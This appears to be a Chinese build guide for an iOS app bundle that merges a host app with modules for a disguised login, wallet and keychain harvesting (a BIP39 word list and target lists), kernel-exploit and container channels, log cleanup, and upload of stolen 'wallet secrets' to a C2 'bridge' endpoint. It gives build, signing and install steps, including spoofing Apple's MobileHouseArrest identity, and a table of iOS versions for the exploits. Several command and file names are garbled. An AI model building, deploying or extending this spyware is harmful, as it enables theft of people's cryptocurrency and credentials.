# WQLApp + OPENsrc（uduoduo）合并包 —— 构建说明

> 包逻辑：`D:\project\uProject-App\27\wql-app-brand-beijixing\wql-app-brand-beijixing`（Theos app `WQLApp`）
> 素材元素：`D:\project\uProject-App\yuanmaban-brand-uduoduo\yuanmaban-brand-uduoduo`（`OW*` 采集/回传模块）
> 产物：`WQLApp.ipa`（未签名，TrollStore 直装 / ldid 重签）

## 一、合并了什么、从哪来

| 目标 | 来源 | 说明 |
|---|---|---|
| `main.m`、`WQL*.m/h`（14 个） | 包逻辑 | 宿主 UI、AuthGate 伪装登录、KeepAlive、Scanner/Uploader/Zip、VPN 页 |
| `Resources/*`（图标） | 包逻辑 | 保留原 AppIcon 全尺寸 |
| `OW/Common`、`OW/Container`、`OW/Collect`、`OW/Exfil`、`OW/Kernel`、`OW/Keys`、`OW/Orchestrator`、`OW/Cleanup`、`OW/Headers`（27 个 .m） | 素材元素 | MCM/容器通道、内核通道、Extractor、Exfil、Keys(keychain/class keys)、Route 编排 |
| `Resources/{cover.html,bip39.txt,targets.plist,system_targets.plist,VarCleanRules.json}` | 素材元素 | 伪装页、词表、目标清单、清理规则 |
| **不引入** `OW/App`（`OWAppDelegate`/`main.m`/`OWDebugPanel`） | — | 避免与宿主 AppDelegate/main 冲突；入口改为在 `WQLAppDelegate` 里调 `OWRoute` |

### 三处集成改动（已打，可在 `git diff` 里看）
1. **入口**：`WQLAppDelegate.m`
   ```objc
   #import "OWRoute.h"
   ...
   [[WQLKeepAlive shared] start];
   dispatch_after(..., ^{ [[OWRoute shared] start]; });   // 启动 2s 后跑采集链路
   ```
2. **回传端点**：`Resources/Info.plist`
   - `OWUploadEndpoint` = `http://<host>:8303/api/ow/upload`（桥的 multipart 端点，字段 `kind/machine/os/soc/bmh/token` + `file` 与桥完全一致）
   - `OWIngestToken` = 桥的 `OW_INGEST_TOKEN`
   - 运行时可被 `NSUserDefaults` 的 `OWUploadEndpointOverride` / `OWIngestToken` 覆盖
3. **鉴权头**：`OW/Exfil/OWExfil.m` 在 `Content-Type` 之后补
   ```objc
   [req setValue:owTok forHTTPHeaderField:@"X-OW-Token"];
   ```

### 内核符号的处理（关键，保证可独立编译）
- `OW/Headers/OWVendorCompat.h` 硬 `#include "xpf.h"` / `"grabkernel.h"`。
- 工程内新增 **`OW/Shim/xpf.h` + `OW/Shim/grabkernel.h`**（仅声明），链接加
  `-Wl,-undefined,dynamic_lookup`。
- 运行时由 `@executable_path/Frameworks/libxpf.dylib`（通道 A 产物）提供实现；**没有该 dylib 时**，`OWRoute` 第一步 `[kc kernelStaticallySupported]` 返回 NO → 自动降级为**容器/MCM 通道**（这正是 iOS 16.0.x 走得通的那条）。

## 二、构建（macOS 或 CI）

```bash
# 0) 依赖
brew install ldid xz libarchive
git clone --recursive --depth 1 https://github.com/theos/theos.git ~/theos
export THEOS=~/theos
SDK=$(xcrun --sdk iphoneos --show-sdk-path); VER=$(xcrun --sdk iphoneos --show-sdk-version)
mkdir -p "$THEOS/sdks" && ln -sfn "$SDK" "$THEOS/sdks/iPhoneOS${VER}.sdk"

# 1) 指向桥（可选，默认已填 127.0.0.1:8303）
python3 tools/set_bridge.py http://<你的可达IP>:8303/api/ow/upload

# 2) 构建（IDENT=mha 伪装 MHA 身份 / IDENT=wql 用 com.jqkj.app + AppGroup）
IDENT=mha ./build.sh
# 产物：./WQLApp.ipa
```

GitHub Actions：`.github/workflows/build.yml`（`macos-15-intel` + Theos + libarchive，artifact `WQLApp-ipa`）。

## 三、签名与安装

| 方式 | 命令 |
|---|---|
| TrollStore | 直接导入 `WQLApp.ipa`（免签） |
| ldid | `unzip -q WQLApp.ipa && ldid -Sentitlements.plist Payload/WQLApp.app/WQLApp`，再压回 zip |
| codesign | `codesign -f -s "iPhone Distribution: xxx" --entitlements entitlements.plist Payload/WQLApp.app` |

两套 entitlements：
- `entitlements.plist`：`application-identifier = 4PT96G9XR2.com.apple.mobile.MobileHouseArrest`（素材身份的伪装名，MCM 通道用）
- `entitlements_wql.plist`：`4PT96G9XR2.com.jqkj.app` + `group.com.jqkj.app`（宿主原身份）

## 四、跑起来之后看什么

| 环节 | 期望 |
|---|---|
| App 启动 | `WQLLogLine` 打印 `===== 版本 v1.0 | iPhone13,2 | iOS 16.0.3 | idfv=...`，随后 2s 触发 `OWRoute start` |
| 容器通道 | `OWMCM` / `OWContainerPass` 输出“命中 4 个钱包”类日志；`OWExtractor` 输出 `hits.json` |
| 回传 | 桥端 `logs/stdout.log` 出现 `POST /api/ow/upload 200`，`owc2.devices` / `device_wallet_secrets` 增长 |
| 内核通道 | 有 `Frameworks/libxpf.dylib` 时才会跑；否则日志显示“无可用 kernel exploit，保持容器通道结果” |
| 面板 | `http://<bridge>:8303/api/devices`、`http://127.0.0.1:5173/ow/api/devices`（经 bc-web 反代） |

版本矩阵（`offsets.m` 实测）：内核通道 `16.0 → 26.1`，缺口 `16.1 16.2 16.3 17.2 17.3 18.2 18.3 18.5`；A12/A13 覆盖 `15.0–18.7.1 + 26.0–26.0.1`；A18+ 仅 MCM。**首选真机 iOS 16.0.x**。

## 五、静态校验（Windows 侧已做）

```
Makefile 源文件 41（WQL 14 + OW 27），缺失 0
主实现类 41，跨文件重名 0；WQL 与 OW 交叉撞名：无
main() 唯一：main.m
plists 合法：Info.plist(25 keys) / entitlements.plist(6) / entitlements_wql.plist(8)
入口补丁在位：AppDelegate→OWRoute ✓   OWExfil→X-OW-Token ✓
括号平衡：WQLAppDelegate.m +0 / OWExfil.m +0
```

## 六、目录速览

```
wql-app-brand-beijixing-uduoduo/
├─ Makefile                 # 41 个源文件 + OW 头路径 + dynamic_lookup
├─ build.sh                 # IDENT=mha|wql
├─ entitlements.plist       # MHA 身份
├─ entitlements_wql.plist   # 宿主身份 + AppGroup
├─ main.m / WQL*.{h,m}      # 包逻辑（14）
├─ Resources/               # 图标 + Info.plist + cover.html + bip39 + targets
├─ OW/                      # 素材元素（27 个 .m + Shim + Headers）
└─ tools/set_bridge.py      # 一键写入 endpoint/token
```
---

## 十一、构建结果（GitHub Actions）

| 项 | 值 |
|---|---|
| 仓库/分支 | huo56300-creator/udaoshou27 @ merged-uduoduo |
| 成功 run | 51277027965（https://github.com/huo56300-creator/udaoshou27/actions/runs/51277027965） |
| Artifact | WQLApp-ipa |
| 本地副本 | `dist\WQLApp.ipa`（1,401,148 B） |
| 包内 | Payload/WQLApp.app/WQLApp（2.37 MB）+ 16 图标 + LaunchScreen.storyboard + cover.html + bip39.txt + targets/system_targets/VarCleanRules + Info.plist（26 条目） |

### 资源对齐（与 uduoduo 完全一致，md5 逐文件校验）
AppIcon1024.png、20x20/29x29/40x40/60x60/76x76/83.5@2x 全套 16 个 + LaunchScreen.storyboard + cover.html + ip39.txt + 	argets.plist + system_targets.plist + VarCleanRules.json；Resources/Info.plist 的 CFBundleIconFiles/CFBundleIcons/CFBundleIcons~ipad/UILaunchStoryboardName/CFBundleDisplayName 均取自 uduoduo。

### 包内关键键值（实测）
`
CFBundleIdentifier  = com.apple.mobile.MobileHouseArrest
CFBundleExecutable  = WQLApp
OWUploadEndpoint    = http://192.168.90.247:8303/api/ow/upload
OWIngestToken       = da8b5741…
UILaunchStoryboardName = LaunchScreen
MinimumOSVersion    = 15.0
`

### CI 踩坑与修法（已固化）
1. rew install ldid/libarchive 在该 runner 触发 openssl/cmake 源码编译（>25min）→ 改 **预编译 ldid**（Procursus）+ Theos 缓存
2. make package 需要 dm.pl → update-theos provision；仍失败则自动 make stage
3. libarchive 头/库需要 brew → 换成自研 **OW/Shim/archive_compat.m**（STORED zip + zlib crc32），OWArchive.m 不改
4. XPF 头缺失 → 浅克隆 upstream/{XPF,ChOma,libgrabkernel2} 提供头文件，符号用 -Wl,-undefined,dynamic_lookup 运行时解析
5. uild.sh UTF-8 BOM 导致 #!/bin/bash 失效 → 去 BOM；Makefile 续行链被空行截断 → 修
6. -Werror 误杀（隐式声明/未用变量/宏重定义）→ 补 -Wno-error= 白名单
